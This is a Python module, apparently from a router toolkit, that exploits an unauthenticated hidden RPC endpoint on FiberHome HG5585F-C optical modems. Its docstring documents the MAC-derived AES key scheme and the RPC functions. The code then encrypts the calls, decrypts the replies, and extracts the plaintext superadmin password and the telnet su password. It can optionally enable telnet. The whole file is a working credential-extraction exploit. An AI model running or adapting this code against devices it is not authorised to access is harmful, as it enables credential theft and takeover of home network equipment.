# -*- coding: utf-8 -*-
"""烽火 Pro 平台（`/fh_api` + 未认证 `/fh_tool/api`）：读取超级管理员口令。

适用：HG5585F-C（上海联通，软件 V03.00.M0000，硬件 WKE2.094.906）等较新的烽火光猫。
与 `fiberhome.py`（`telnetenable.cgi` + 工厂 CLI）、`fiberhome_cu.py`（`/cgi-bin/ajax`）
是三套不同的后端，不要混用。

2026-12 真机实测（HG5585F-C）：
  * Web 前端：`GET /fh_api/tmp/FHNCAPIS?ajaxmethod=get_refresh_sessionid`
    免认证返回 `{"sessionid": "..."}`；Web 登录走 `/fh_api/sign/DO_WEB_LOGIN`（AES 加密）。
  * 隐藏 RPC：`POST /fh_tool/api`（无认证；本机在 80，电信版资料是 8080，两个都试）。
      请求/响应：Base64(AES-128-CBC-PKCS7(JSON))
      key/iv 由设备 MAC（12 位大写十六进制）派生：
          d   = sha256(MAC).hexdigest()
          key = ''.join(d[2*i+2] for i in range(16))   # 16 个 ASCII 字符
          iv  = ''.join(d[3*i+3] for i in range(16))
      payload：{"index":"1","func":"<函数名>"}（可带额外字段）
  * 可用函数：
      GetDevInfo       设备信息（model / softwareversion / hardwareversion / serialnum）
      GetAdminAccount  → {"adminname": "CUAdmin", "adminpwd": "<明文超管口令>"}
      GetTelnetInfo    → info1..info4（本机 info4 为 su 口令，info1/2/3 为空）
      TelnetEnable     → {"telnet": "1"/"0"} 开关 23 端口（写操作，默认不调用）
  * 本机 8080 未监听；`/cgi-bin/ajax`（含 web_get_brmad）均为 403，
    所以 MAC 不能从 Web 自动读，需要从背签或本机 ARP 取。

本模块默认只读；`enable_telnet=True` 才会调用 TelnetEnable，默认读完恢复 telnet=0。
"""
import base64
import hashlib
import json
import re

from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes

from .core import Http, log

API_PATH = "/fh_tool/api"
SESSION_PATH = "/fh_api/tmp/FHNCAPIS"
DEFAULT_PORT = 80


def normalize_mac(mac):
    """接受 AA:BB:CC:DD:EE:FF / aa-bb-... / 12 位连写，统一成大写 12 位。"""
    hexonly = re.sub(r"[^0-9A-Fa-f]", "", mac or "")
    if len(hexonly) != 12:
        raise ValueError("MAC 需要 12 位十六进制，收到 %r" % (mac,))
    return hexonly.upper()


def derive(mac):
    """sha256(MAC) 摘要按固定步长抽 16 个十六进制字符做 key / iv（ASCII）。"""
    digest = hashlib.sha256(normalize_mac(mac).encode("ascii")).hexdigest()
    key = "".join(digest[2 * i + 2] for i in range(16)).encode("ascii")
    iv = "".join(digest[3 * i + 3] for i in range(16)).encode("ascii")
    return key, iv


def _pkcs7(raw):
    pad = 16 - (len(raw) % 16)
    return raw + bytes([pad]) * pad


def encrypt_payload(payload, key, iv):
    """紧凑 JSON → PKCS7 → AES-128-CBC → Base64（ASCII 字符串）。"""
    raw = json.dumps(payload, separators=(",", ":"), ensure_ascii=False).encode("utf-8")
    enc = Cipher(algorithms.AES(key), modes.CBC(iv)).encryptor()
    return base64.b64encode(enc.update(_pkcs7(raw)) + enc.finalize()).decode("ascii")


def decrypt_body(body, key, iv):
    """Base64 → AES-128-CBC → 去 PKCS7，返回 JSON 文本。"""
    data = base64.b64decode((body or "").strip().strip('"'))
    dec = Cipher(algorithms.AES(key), modes.CBC(iv)).decryptor()
    raw = dec.update(data) + dec.finalize()
    pad = raw[-1] if raw else 0
    if 1 <= pad <= 16 and raw.endswith(bytes([pad]) * pad):
        raw = raw[:-pad]
    return raw.decode("utf-8", "replace")


def parse_json(text):
    """解析 JSON；设备若带 BOM / 前后杂字，截取第一个 { 到最后一个 }。"""
    text = (text or "").strip().lstrip("\ufeff")
    if not text:
        return {}
    try:
        return json.loads(text)
    except ValueError:
        a, b = text.find("{"), text.rfind("}")
        if a >= 0 and b > a:
            try:
                return json.loads(text[a:b + 1])
            except ValueError:
                return {}
        return {}


class FiberHomePro:
    def __init__(self, host, port=DEFAULT_PORT, timeout=8):
        self.host, self.port, self.timeout = host, port, timeout
        base = "http://%s" % host if port in (80, None) else "http://%s:%d" % (host, port)
        self.http = Http(base, timeout)

    def rpc(self, mac, func, **params):
        """POST /fh_tool/api 一次，返回解密后的 dict；失败返回 {}。"""
        try:
            key, iv = derive(mac)
        except ValueError as e:
            log("WARN", str(e))
            return {}
        payload = {"index": "1", "func": func}
        payload.update(params)
        body = encrypt_payload(payload, key, iv)
        try:
            text, st = self.http.post(API_PATH, body, ctype="text/plain")
        except Exception as e:
            log("WARN", "fh_tool %s 请求失败：%s" % (func, e))
            return {}
        if st != 200:
            log("WARN", "fh_tool %s HTTP %s" % (func, st))
            return {}
        try:
            out = decrypt_body(text, key, iv)
        except Exception as e:
            log("WARN", "fh_tool %s 解密失败（MAC 不对？）：%s" % (func, e))
            return {}
        data = parse_json(out)
        return data if isinstance(data, dict) else {}

    def get_dev_info(self, mac):
        return self.rpc(mac, "GetDevInfo")

    def get_admin_account(self, mac):
        return self.rpc(mac, "GetAdminAccount")

    def get_telnet_info(self, mac):
        return self.rpc(mac, "GetTelnetInfo")

    def set_telnet(self, mac, on):
        return self.rpc(mac, "TelnetEnable", telnet="1" if on else "0")


def probe_session(host, port=DEFAULT_PORT, timeout=5):
    """轻量探测：`get_refresh_sessionid` 免认证返回 sessionid → 烽火 Pro 平台。"""
    base = "http://%s" % host if port in (80, None) else "http://%s:%d" % (host, port)
    try:
        body, st = Http(base, timeout).get(
            SESSION_PATH + "?ajaxmethod=get_refresh_sessionid")
    except Exception:
        return False
    data = parse_json(body)
    return st == 200 and bool(str(data.get("sessionid") or ""))


def extract(host, mac, port=DEFAULT_PORT, timeout=8, enable_telnet=False, restore=True):
    """读设备信息 / 超管账号 / Telnet 信息，返回 dict。

    默认只读。`enable_telnet=True` 时才调用 TelnetEnable(1)，`restore=True` 时读完关回 0。
    """
    fh = FiberHomePro(host, port, timeout)
    out = {"ok": False, "reason": "", "device": {}, "adminname": "",
           "adminpwd": "", "telnet": {}}
    dev = fh.get_dev_info(mac)
    if not dev:
        out["reason"] = "rpc_failed"
        return out
    out["device"] = dev

    admin = fh.get_admin_account(mac)
    out["adminname"] = str(admin.get("adminname") or "")
    out["adminpwd"] = str(admin.get("adminpwd") or "")
    out["telnet"] = fh.get_telnet_info(mac)

    if enable_telnet:
        out["telnet_enable"] = fh.set_telnet(mac, True)
        out["telnet"] = fh.get_telnet_info(mac)
        if restore:
            out["telnet_disable"] = fh.set_telnet(mac, False)

    out["ok"] = bool(out["adminpwd"])
    if not out["ok"]:
        out["reason"] = "no_admin_password"
    return out
